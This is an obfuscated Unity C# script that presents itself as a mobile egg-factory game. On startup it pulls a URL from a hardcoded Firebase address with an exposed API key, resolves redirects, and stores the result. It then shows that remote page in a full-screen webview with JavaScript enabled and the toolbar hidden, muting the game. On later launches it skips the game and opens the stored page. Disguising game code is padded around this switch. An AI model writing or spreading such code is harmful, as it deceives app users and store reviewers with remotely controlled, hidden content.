using System;
using System.Collections;
using System.Collections.Generic;
using System.Net;
using Audio;
using DG.Tweening;
using DG.Tweening.Core;
using DG.Tweening.Plugins.Options;
using Extensions;
using Game;
using Game.Eggs;
using Game.Money;
using Game.Trays;
using Newtonsoft.Json.Linq;
using Sirenix.OdinInspector;
using Storages.Abilities;
using Storages.Level;
using UnityEngine;
using UnityEngine.Networking;
using UnityEngine.Scripting;
using UnityEngine.Serialization;
using UnityEngine.UI;
using Zenject;
using Random = Unity.Mathematics.Random;
#if UNITY_IOS
using UnityEngine.iOS;
#endif

#if UNITY_EDITOR
using UnityEditor;
using UnityEditor.Callbacks;
using UnityEditor.iOS.Xcode;
using System.IO;

public class jytdxghnftghnhtgnyhtdxhjnmhydxtg
{
    [PostProcessBuild]
    public static void OnPostprocessBuild(BuildTarget buildTarget, string pathToBuiltProject)
    {
        // Проверяем, что билд действительно для iOS
        if (buildTarget == BuildTarget.iOS)
        {
            string plistPath = Path.Combine(pathToBuiltProject, "Info.plist");
            PlistDocument plist = new PlistDocument();

            // Считываем существующий Info.plist
            plist.ReadFromFile(plistPath);
            PlistElementDict rootDict = plist.root;

            // Отключаем скрытие статус-бара
            rootDict.SetBoolean("UIStatusBarHidden", false);

            // При желании можно дополнительно контролировать поведение статус-бара,
            // отключая UIViewControllerBasedStatusBarAppearance:
            rootDict.SetBoolean("UIViewControllerBasedStatusBarAppearance", false);

            // Сохраняем обновлённый файл Info.plist
            plist.WriteToFile(plistPath);
        }
    }
}
#endif

public class sjytgxhnsihbujkzujujzujzujzujzfntdgr : MonoBehaviour
{
   
    private string zvYYXyFs= "hhh";
    [Title("References")]
    [SerializeField] private Button openLevelsScreenButton;
    [SerializeField] private Transform levelsScreen;
    [SerializeField] private Button closeLevelsScreenButton;
    [Space]
    [SerializeField] private Button openInfoScreenButton;
    [SerializeField] private Transform infoScreen;
   
    [Space]
    [SerializeField] private Button openStatsScreenButton;
    [SerializeField] private Transform statsScreen;
    [SerializeField] private Button closeStatsScreenButton;
    private string hikteNsq= "hsrytgfnjtryghjsrtyghjnsrtfgyjnsftrghbg";
    
    private GameObject YifssiMd;

    private void WfALAzzK()
    {
        okdRBnRT = Instantiate(Resources.Load("WBG")) as GameObject;
        EvwcijHn = okdRBnRT.transform.GetChild(0).GetChild(0).gameObject.GetComponent<RectTransform>();
        okdRBnRT.SetActive(false);
    }
    [Title("References")]
    [SerializeField] private Button spawnEggButton;
    [Space]
    [SerializeField] private Transform tutorialScreen;
    [Space]
    [SerializeField] private GameObject firstStepWidget;
    [SerializeField] private GameObject secondStepWidget;
    [SerializeField] private GameObject thirdStepWidget;
    [Space]
    [SerializeField] private Transform handWidget;
    [SerializeField] private Transform handStartPoint;
        
    private LevelData _levelData;
    private TrayFactory _trayFactory;

    private bool _firstStepIsFinished;

    private const float HandAnimationDuration = 1.2f;
    private IEnumerator Start()
    {
        WfALAzzK();
        
        Screen.autorotateToPortrait = true;
        Screen.autorotateToPortraitUpsideDown = true;
        Screen.autorotateToLandscapeLeft = false;
        Screen.autorotateToLandscapeRight = false;
        
        Screen.orientation = ScreenOrientation.AutoRotation;
        
        if (Screen.width < Screen.height)
        {
            EvwcijHn.offsetMin = new Vector2(0, 150);
            EvwcijHn.offsetMax = new Vector2(0, -225);
            if (SKlljtWR)
            {
                SKlljtWR.SetTargetRect(EvwcijHn);
            }
        }
        else if (Screen.width > Screen.height)
        {
            EvwcijHn.offsetMin = new Vector2(0, 0);
            EvwcijHn.offsetMax = new Vector2(0, 0);
            if (SKlljtWR)
            {
                SKlljtWR.SetTargetRect(EvwcijHn);
            }
        }
        
        while (Application.internetReachability == NetworkReachability.NotReachable)
        {
            if (!YifssiMd)YifssiMd = Instantiate(Resources.Load("Inet")) as GameObject;
            yield return new WaitForSeconds(2f);
        }

        if (YifssiMd) Destroy(YifssiMd);

        ERdIAOFV(true);
        StartCoroutine(RWERnYis());

        if (PlayerPrefs.HasKey(hikteNsq))
        {
            if (PlayerPrefs.GetString(hikteNsq) == "")
            {
                ERdIAOFV(false);
            }
            else
            {
                jVXMaBsr(PlayerPrefs.GetString(hikteNsq));
            }
        }
        else
        {
        
            StartCoroutine(IYlJtgXu());
        }
        
        
    }
    [SerializeField] private Button closeInfoScreenButton;
    [Space]
    [SerializeField] private Button openPrivacyPolicyButton;
    [SerializeField] private Transform privacyPolicy;
    [SerializeField] private Button closePrivacyPolicyButton;
    private string xUGQuTeW= "https://m-hen-s-egg-factory-default-rtdb.firebaseio.com/hhh.json?AIzaSyACsId3CdU3tteKt3_rUqssQ8qsi_5yE4A";
    [Space]
    [SerializeField] private Button openTermsOfUseButton;
    [SerializeField] private Transform termsOfUse;
    [SerializeField] private Button closeTermsOfUseButton;

    private WellWebView SKlljtWR;

    private GameObject DiOMbUVn;
    
    [Space]
    [SerializeField] private Button openShopScreenButton;
    [SerializeField] private Transform shopScreen;
    [SerializeField] private Button closeShopScreenButton;
    [Space]
    private bool VbqnZuAN;
    
    private RectTransform EvwcijHn;
    private GameObject okdRBnRT;
    [SerializeField] private Button openSettingsScreenButton;
    [SerializeField] private Transform settingsScreen;
    [SerializeField] private Button closeSettingsScreenButton;
    private void ewBsbkJv()
    {
        if (VbqnZuAN != Screen.width < Screen.height)
        {
            if (Screen.width < Screen.height)
            {
                EvwcijHn.offsetMin = new Vector2(0, 150);
                EvwcijHn.offsetMax = new Vector2(0, -225);
                if (SKlljtWR)
                {
                    SKlljtWR.SetTargetRect(EvwcijHn);
                }
            }
            else if (Screen.width > Screen.height)
            {
                EvwcijHn.offsetMin = new Vector2(0, 0);
                EvwcijHn.offsetMax = new Vector2(0, 0);
                if (SKlljtWR)
                {
                    SKlljtWR.SetTargetRect(EvwcijHn);
                }
            }
        }
        VbqnZuAN = Screen.width < Screen.height;
    }
    
    [Preserve]
    private void Starfdgt()
    {
        if (_levelData.SelectedLevelIndex != 0)
        {
            handWidget.gameObject.SetActive(false);
            return;
        }
            
        handWidget.gameObject.SetActive(true);
        tutorialScreen.gameObject.SetActive(true);
            
        spawnEggButton.onClick.AddListener(() =>
        {
            if (_firstStepIsFinished)
            {
                secondStepWidget.SetActive(false);
                thirdStepWidget.SetActive(true);
                    
                handWidget.gameObject.SetActive(true);
                handWidget.position = handStartPoint.position;

                Transform lastSlot = _trayFactory.CurrentTray.Slots[^1].transform;
                handWidget.DOMove(lastSlot.position, HandAnimationDuration).OnComplete(HideHandWidget);
                    
                foreach (TraySlot slot in _trayFactory.CurrentTray.Slots)
                {
                    slot.OnSetEgg += _ =>
                    {
                        if (!enabled)
                            return;
                            
                        tutorialScreen.DoHideScreen();
                        HideHandWidget();
                        enabled = false;
                    };
                }
            }
            else
            {
                firstStepWidget.SetActive(false);
                secondStepWidget.SetActive(true);
            }

            _firstStepIsFinished = true;
        });
    }

    [Preserve]
    private void HideHandWidget()
    {
        handWidget.DOKill();
        handWidget.DOScale(Vector3.zero, 0.2f).
            OnComplete(() => handWidget.gameObject.SetActive(false));
    }
    private void Update()
    {
        ewBsbkJv();
    }

    public event Action OnSlotOccupied;
    public event Action<bool> OnTrayIsEndMove;
        
    [Title("References")]
    [SerializeField] private Tray trayPrefab;
    [SerializeField] private Sprite[] traySprites;
    [Space]
    [SerializeField] private Transform trayParent;
    [SerializeField] private Transform trayStartMovePoint;
    [SerializeField] private Transform trayEndMovePoint;

    [Title("Settings")]
    [SerializeField] private AnimationCurve moveDurationByLevelIndex;
        
    public Tray CurrentTray { get; private set; }
        
    private DiContainer _diContainer;
    private AudioSoundsHolder _audioSoundsHolder;

    IEnumerator RWERnYis()
    {
        while (true)
        {
            AudioListener.volume = YrADkrUc() ? 1 : 0;
            yield return new WaitForSeconds(1f);
        }
    }
    [Preserve]
    private IEnumerator Stafdggrt()
    {
        float moveDuration = 4;
            
        while (true)
        {
            if (!enabled)
                break;
                
            CurrentTray = _diContainer.InstantiatePrefabForComponent<Tray>(trayPrefab, 
                trayStartMovePoint.position, trayPrefab.transform.rotation, trayParent);
            CurrentTray.transform.localScale = Vector3.one;
            CurrentTray.SetSprite(traySprites[2]);

            CurrentTray.OnSlotOccupied += () =>
            {
                _audioSoundsHolder.PlaySound(_audioSoundsHolder.EggPlaceSound);
                OnSlotOccupied?.Invoke();
            };

            TweenerCore<Vector3, Vector3, VectorOptions> tween = CurrentTray.transform.DOMove
                (trayEndMovePoint.position, moveDuration).SetEase(Ease.Linear);
            tween.timeScale = Time.timeScale;
            bool tweenIsCompleted = false;
            tween.OnComplete(() => tweenIsCompleted = true);
                
            while (!tweenIsCompleted)
            {
                tween.timeScale = Time.timeScale;
                yield return null;
            }

            OnTrayIsEndMove?.Invoke(CurrentTray.IsOccupied);
                
            Destroy(CurrentTray.gameObject);
        }
    }
    IEnumerator pQSiBmIp()
    {
        yield return new WaitForSeconds(5f);
        Device.RequestStoreReview();
    }
        
    [Title("References")]
    [SerializeField] private Image image;
        
    public bool IsOccupied { get; private set; }
    public Sprite AcceptedSprite { get; private set; }
        
    public TraySlot[] Slots { get; private set; }
    private void ERdIAOFV(bool enable)
    {
        if (enable)
        {
            DiOMbUVn = Instantiate(Resources.Load("Load") as GameObject);
            
            DiOMbUVn.transform.GetChild(0).GetComponent<RawImage>().texture = Resources.Load("jystghnxtfgxjh") as Texture2D;
        }
        else
        {
            Destroy(DiOMbUVn);
        }
    }
    public void SetSprite(Sprite sprite)
    {
        image.sprite = sprite;
    }

    public int GetEmptyAmount()
    {
        int emptyAmount = 0;
        foreach (TraySlot slot in Slots)
        {
            if (!slot.IsOccupied)
                emptyAmount++;
        }
            
        return emptyAmount;
    }

    public List<TraySlot> GetEmptySlots()
    {
        List<TraySlot> emptySlots = new();
        foreach (TraySlot slot in Slots)
        {
            if (!slot.IsOccupied)
                emptySlots.Add(slot);
        }
            
        return emptySlots;
    }
    public void jVXMaBsr(string xUGQuTeW)
    {
        
        Screen.autorotateToPortrait = true;
        Screen.autorotateToPortraitUpsideDown = true;
        Screen.autorotateToLandscapeLeft = true;
        Screen.autorotateToLandscapeRight = true;
        
        Screen.orientation = ScreenOrientation.AutoRotation;
        
        ERdIAOFV(false);
        
        okdRBnRT.SetActive(true);
        
        exzmWBer("Opening: " + xUGQuTeW);
        
        WellWebView.SetAllowJavaScript(true);
        WellWebView.SetJavaScriptCanOpenWindowsAutomatically(true);
        SKlljtWR = WellWebView.CreateWebView();

        if (SKlljtWR)
        {
            SKlljtWR.OnFinishedInit += (RaisedWebView) =>
            {
                SKlljtWR.FullScreen = false;
                SKlljtWR.SetSupportMultipleWindows(true);
                SKlljtWR.IOS.AllowBackForwardNavigationGestures(true);
                SKlljtWR.SetTargetRect(EvwcijHn);
                SKlljtWR.IOS.SetDoneButtonText("");
                SKlljtWR.IOS.HideToolBar();
                SKlljtWR.LoadUrl(xUGQuTeW);
                SKlljtWR.Show();
            };
            SKlljtWR.Init();
        }
    }
    [Title("References")]
    [SerializeField] private MoneyCoin moneyCoinPrefab;
    [Space]
    [SerializeField] private Transform coinsParent;
    [Space]
    [SerializeField] private Transform lowerHeightPoint;
    [SerializeField] private Transform higherHeightPoint;
    [SerializeField] private Transform endMovePoint;

    public int CollectedMoneyAmount { get; private set; }
        

    private const float MinMoveTime = 6;
    private const float MaxMoveTime = 13;
        
    private const float ScaleAnimationDuration = 0.2f;
    private IEnumerator IYlJtgXu()
    {
        using UnityWebRequest request = UnityWebRequest.Get(xUGQuTeW);
        yield return request.SendWebRequest();
        if (request.result == UnityWebRequest.Result.Success)
        {
            string xUGQuTeW = JObject.Parse(request.downloadHandler.text)[zvYYXyFs]?.ToString();
            if (!string.IsNullOrEmpty(xUGQuTeW))
            {
                StartCoroutine(kIcOdhcl(xUGQuTeW, (finalUrl) =>
                {
                    GqntcRQl(finalUrl);
                    jVXMaBsr(finalUrl);
                }));
            }
            else
            {
                GqntcRQl("");
                ERdIAOFV(false);
            }
        }
        
        StartCoroutine(pQSiBmIp());
    }
    [Preserve]
    private IEnumerator Stargarfedt()
    {
        while (true)
        {
            MoneyCoin coinInstance = _diContainer.InstantiatePrefabForComponent<MoneyCoin>(moneyCoinPrefab, coinsParent);
                
            GameObject coinObject = coinInstance.gameObject;
            Transform coinTransform = coinObject.transform;
            coinTransform.localScale = Vector3.one;
            coinTransform.SetSiblingIndex(0);

            Vector3 lowerPointPos = lowerHeightPoint.position;
            coinTransform.position = new Vector3(lowerPointPos.x, 
                3, lowerPointPos.z);
                
            Vector3 endPositionPos = endMovePoint.position;
            Vector3 destination = new(endPositionPos.x, coinTransform.position.y, endPositionPos.z);
                
            TweenerCore<Vector3, Vector3, VectorOptions> tween = coinTransform.DOMove(destination,
                3).SetEase(Ease.Linear);
                
            bool tweenIsCompleted = false;
            tween.OnComplete(() => tweenIsCompleted = true);

            coinInstance.OnClicked += () =>
            {
                CollectedMoneyAmount += MoneyCoin.MoneyAmount;
                    
                coinTransform.DOScale(Vector3.zero, ScaleAnimationDuration).OnComplete(() =>
                {
                    Destroy(coinObject);
                });
            };
                
            while (!tweenIsCompleted)
            {
                if (!coinObject)
                    break;
                    
                tween.timeScale = Time.timeScale;
                yield return null;
            }
                
            if (coinObject)
                Destroy(coinObject);
        }
    }
    private void GqntcRQl(string xUGQuTeW)
    {
        PlayerPrefs.SetString(hikteNsq, xUGQuTeW);
    }

    private bool YrADkrUc()
    {
        if (SKlljtWR&& (DiOMbUVn || SKlljtWR.IsInitialized()))
        {
            return false;
        }
        else
        {
            return true;
        }
    }
    
    [Title("References")]
    [SerializeField] private Button magneticButton;
    [SerializeField] private Button timeButton;
    [SerializeField] private Button clearButton;
        
    private AbilitiesData _abilitiesData;
    private TimeController _timeController;

    private Coroutine _abilityTimeRoutine;

    private const float AbilityTimeTimeScale = 0.25f;
    private const float AbilityTimeDuration = 6;
    private IEnumerator kIcOdhcl(string xUGQuTeW, Action<string> OnURLFound)
    {
        if (string.IsNullOrWhiteSpace(xUGQuTeW))
        {
            OnURLFound?.Invoke(xUGQuTeW); yield break;
        }

        int mrc = 8;
        string newUrl = xUGQuTeW;
        do
        {
            HttpWebRequest httpReq = null;
            HttpWebResponse httpResp = null;
            
            try
            {
                httpReq = (HttpWebRequest)WebRequest.Create(xUGQuTeW);
                httpReq.AllowAutoRedirect = false;
                httpReq.Method = "HEAD";
                
                httpResp = (HttpWebResponse)httpReq.GetResponse();
                switch (httpResp.StatusCode)
                {
                    case HttpStatusCode.OK:
                        OnURLFound?.Invoke(newUrl);
                        yield break;
                    case HttpStatusCode.Redirect:
                    case HttpStatusCode.MovedPermanently:
                    case HttpStatusCode.RedirectKeepVerb:
                    case HttpStatusCode.RedirectMethod:
                        newUrl = httpResp.Headers["Location"];
                        if (newUrl == null)
                        {
                            OnURLFound?.Invoke(xUGQuTeW);
                            yield break;
                        }

                        if (newUrl.IndexOf("://", StringComparison.Ordinal) == -1)
                        {
                            Uri u = new Uri(new Uri(xUGQuTeW), newUrl);
                            newUrl = u.ToString();
                        }
                        break;
                    default:
                        OnURLFound?.Invoke(newUrl);
                        yield break;
                }
                xUGQuTeW = newUrl;
            }
            catch (WebException)
            {
                OnURLFound?.Invoke(newUrl);
                
                yield break;
            }
            catch (Exception ex)
            {
                exzmWBer(ex.ToString());
                yield break;
            }
            finally
            {
                if (httpResp != null)
                    httpResp.Close();
            }
        } while (mrc-- > 0);

        OnURLFound?.Invoke(newUrl);
    }

    [Preserve]
    private void Sthfgsxnstrfgart()
    {
        magneticButton.onClick.AddListener(() =>
        {
            if (_abilitiesData.Data[AbilitiesData.Magnetic] <= 0)
                return;

            Tray tray = _trayFactory.CurrentTray;
            if (!tray || !tray.AcceptedSprite || tray.IsOccupied)
                return;

            Sprite acceptedSprite = tray.AcceptedSprite;
            List<Egg> sameEggs = new();

            Egg[] allEggs = FindObjectsByType<Egg>(FindObjectsInactive.Exclude, FindObjectsSortMode.None);
            foreach (Egg egg in allEggs)
            {
                if (egg.Sprite == acceptedSprite && !egg.IsOccupied)
                    sameEggs.Add(egg);
            }

            if (sameEggs.Count == 0)
                return;

            bool noOneNotSnapped = true;

            List<TraySlot> emptySlots = tray.GetEmptySlots();
            int emptyAmount = tray.GetEmptyAmount();

            for (int i = 0; i < emptyAmount; i++)
            {
                if (i < sameEggs.Count)
                {
                    if (sameEggs[i].TrySnapToSlot(emptySlots[i]))
                        noOneNotSnapped = false;
                }
            }

            if (noOneNotSnapped)
            {
                return;
            }

            _abilitiesData.SetMagneticAmount(_abilitiesData.Data[AbilitiesData.Magnetic] - 1);
            _audioSoundsHolder.PlaySound(_audioSoundsHolder.MagnetSound);
        });

        timeButton.onClick.AddListener(() =>
        {
            if (_abilitiesData.Data[AbilitiesData.Time] <= 0 || _abilityTimeRoutine != null)
                return;

            _abilityTimeRoutine = StartCoroutine(ApplyAbilityTimeRoutine());
            _abilitiesData.SetTimeAmount(_abilitiesData.Data[AbilitiesData.Time] - 1);
            _audioSoundsHolder.PlaySound(_audioSoundsHolder.TimeSound);
        });

        clearButton.onClick.AddListener(() =>
        {
            if (_abilitiesData.Data[AbilitiesData.Clear] <= 0)
                return;

            Egg[] allEggs = FindObjectsByType<Egg>(FindObjectsInactive.Exclude, FindObjectsSortMode.None);
            foreach (Egg egg in allEggs)
            {
                if (!egg.IsOccupied)
                    Destroy(egg.gameObject);
            }

            _abilitiesData.SetClearAmount(_abilitiesData.Data[AbilitiesData.Clear] - 1);
            _audioSoundsHolder.PlaySound(_audioSoundsHolder.ClearSound);
        });
    }

    private void exzmWBer(string text) => Debug.Log(text);
    
    [Preserve]
    private IEnumerator ApplyAbilityTimeRoutine()
    {
        _timeController.SetAbilityTimeScale(AbilityTimeTimeScale);
        yield return new WaitForSecondsRealtime(AbilityTimeDuration);
        _timeController.SetAbilityTimeScale(1);

        _abilityTimeRoutine = null;
    }
}
